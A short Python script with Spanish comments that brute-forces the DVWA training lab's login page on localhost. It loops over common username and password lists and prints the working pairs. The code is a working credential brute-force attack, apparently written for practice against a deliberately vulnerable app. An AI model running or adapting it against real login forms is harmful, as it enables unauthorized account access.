import requests

url = "http://localhost:8888/vulnerabilities/brute/"
usuarios = [
    "admin", "user", "guest", "test", "root", "administrator",
    "dvwa", "demo", "info", "mysql", "user1", "user2", "test1", "test2", "superuser", "manager", "support", "sysadmin", "security", "backup"
]
passwords = [
    "admin", "password", "123456", "12345", "1234", "password1", "qwerty", "letmein", "root", "toor", "guest", "test",
    "dvwa", "demo", "info", "mysql", "user", "user1", "user2", "test1", "test2", "superuser", "manager", "support", "sysadmin", "security", "backup", "passw0rd", "12345678", "abc123", "welcome", "login", "admin123", "administrator"
]

# Cabecera HTTP utilizada: Cookie de sesión y nivel de seguridad
cookies = {
    "security": "low",
    "PHPSESSID": "eombmd02hqdd5u8n902i59t0g7"  # Cambia por tu sesión activa
}

validos = []
for user in usuarios:
    for pwd in passwords:
        params = {
            "username": user,
            "password": pwd,
            "Login": "Login"
        }
        r = requests.get(url, params=params, cookies=cookies)
        if "Welcome to the password protected area" in r.text:
            print(f"Válido: {user} / {pwd}")
            validos.append((user, pwd))
            if len(validos) == 2:
                exit()
